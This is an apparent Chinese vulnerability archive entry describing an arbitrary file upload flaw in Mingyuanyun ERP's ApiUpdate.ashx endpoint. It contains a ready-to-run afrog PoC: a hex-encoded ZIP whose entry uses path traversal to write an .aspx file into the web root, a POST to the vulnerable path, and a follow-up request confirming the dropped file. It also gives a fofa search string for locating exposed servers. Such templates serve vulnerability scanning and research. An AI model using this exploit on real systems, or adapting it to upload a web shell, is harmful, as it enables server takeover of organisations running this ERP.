---
title: 'mingyuanyun-erp-apiupdate-fileupload: 明源云 ERP系统 接口管家 ApiUpdate.ashx 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 明源云
product: 明源云ERP系统 接口管家
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/mingyuanyun-erp-apiupdate-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/ud_bS1KJfHefk0zDrymB2VtPoA8Hen8K60KkgDDs4-1Mu8WrhaqgOYZ8uiOJvS4T5pJzig1GDZqn2T-K_sWW_Nt7O1eho4bL_pmluLEh5h2YQN-9hM_hjMljw4B8fVUn47TcW0jAKrclign3okcgE9YTAn6Oc4T69j5fXKpuw7boIbMfvfJCrZo
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%98%8E%E6%BA%90%E4%BA%91-ERP%E7%B3%BB%E7%BB%9F-%E6%8E%A5%E5%8F%A3%E7%AE%A1%E5%AE%B6-ApiUpdate.ashx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.15/%E6%98%8E%E6%BA%90%E4%BA%91ERP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3%E7%AE%A1%E5%AE%B6ApiUpdate.ashx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.py
- https://www.lsgx.com.cn/info/tzgg_info/8893.html
- https://wxb.fzu.edu.cn/info/1015/1775.htm
- https://stack.chaitin.com/vuldb/detail/87c098d3-0e87-4e9f-b646-59958f0aa025
- https://ask.csdn.net/questions/9053372
- https://www.ddpoc.com/DVB-2023-4981.html
- https://jiwo.org/ken/detail.php?id=3328
- https://cn-sec.com/archives/2327330.html
- https://cn-sec.com/archives/1960112.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%98%8E%E6%BA%90%E4%BA%91%20ERP%20ApiUpdate.ashx%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# mingyuanyun-erp-apiupdate-fileupload: 明源云 ERP系统 接口管家 ApiUpdate.ashx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ud_bS1KJfHefk0zDrymB2VtPoA8Hen8K60KkgDDs4-1Mu8WrhaqgOYZ8uiOJvS4T5pJzig1GDZqn2T-K_sWW_Nt7O1eho4bL_pmluLEh5h2YQN-9hM_hjMljw4B8fVUn47TcW0jAKrclign3okcgE9YTAn6Oc4T69j5fXKpuw7boIbMfvfJCrZo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：明源云ERP系统 接口管家
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

明源云 ERP系统接口管家 ApiUpdate.ashx 文件存在任意文件上传漏洞，攻击者通过构造特殊的ZIP压缩包可以上传任意文件，控制服务器漏洞存在于某端口下的接口管家服务fofa: "接口管家站点正常！"

## PoC

```yaml
id: mingyuanyun-erp-apiupdate-fileupload

info:
  name: 明源云 ERP系统 接口管家 ApiUpdate.ashx 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    明源云 ERP系统接口管家 ApiUpdate.ashx 文件存在任意文件上传漏洞，攻击者通过构造特殊的ZIP压缩包可以上传任意文件，控制服务器
    漏洞存在于某端口下的接口管家服务
    fofa: "接口管家站点正常！"
  tags: mingyuanyun,fileupload
  created: 2023/09/05

set:
  hexbody: hexdecode("504B030414000000080063740E576AE37B2383000000940000001D0000002E2E2F2E2E2F2E2E2F666463636C6F75642F5F2F746573742E6173707825CC490AC2401404D0BDA7685A02C9A62F90288A22041C42E2B0FE4A11033DD983E0EDFDE2AEA8575453AC444723C49EEC98392CE4662E45B16C185AE35D48E24806D1D3836DF8C404A3DAD37F227A066723D42D4C09A53C23A66BD65656F56ED2505B68703F20BC11D4817C47E959F678651EAA4BD06A7D8F4EE7841F5455CDB7B32F504B0102140314000000080063740E576AE37B2383000000940000001D00000000000000000000008001000000002E2E2F2E2E2F2E2E2F666463636C6F75642F5F2F746573742E61737078504B050600000000010001004B000000BE0000000000")
rules:
  r0:
    request:
      method: POST
      path: /myunke/ApiUpdateTool/ApiUpdate.ashx?apiocode=a
      body: "{{hexbody}}"
    expression: response.status == 200 && response.body.bcontains(b'{"Message":"OK"}')
  r1:
    request:
      method: GET
      path: /fdccloud/_/test.aspx
    expression: response.status == 200 && response.body.bcontains(b'TestVuln')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_mingyuanyun-erp-apiupdate-fileupload-明源云-erp系统-接口管家-apiupdate-ashx-任意文件上传漏洞.yaml`](../../pocs/2025/2025_mingyuanyun-erp-apiupdate-fileupload-明源云-erp系统-接口管家-apiupdate-ashx-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/mingyuanyun-erp-apiupdate-fileupload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%98%8E%E6%BA%90%E4%BA%91-ERP%E7%B3%BB%E7%BB%9F-%E6%8E%A5%E5%8F%A3%E7%AE%A1%E5%AE%B6-ApiUpdate.ashx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.15/%E6%98%8E%E6%BA%90%E4%BA%91ERP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3%E7%AE%A1%E5%AE%B6ApiUpdate.ashx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.py
- https://www.lsgx.com.cn/info/tzgg_info/8893.html
- https://wxb.fzu.edu.cn/info/1015/1775.htm
- https://stack.chaitin.com/vuldb/detail/87c098d3-0e87-4e9f-b646-59958f0aa025
- https://ask.csdn.net/questions/9053372
- https://www.ddpoc.com/DVB-2023-4981.html
- https://jiwo.org/ken/detail.php?id=3328
- https://cn-sec.com/archives/2327330.html
- https://cn-sec.com/archives/1960112.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%98%8E%E6%BA%90%E4%BA%91%20ERP%20ApiUpdate.ashx%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
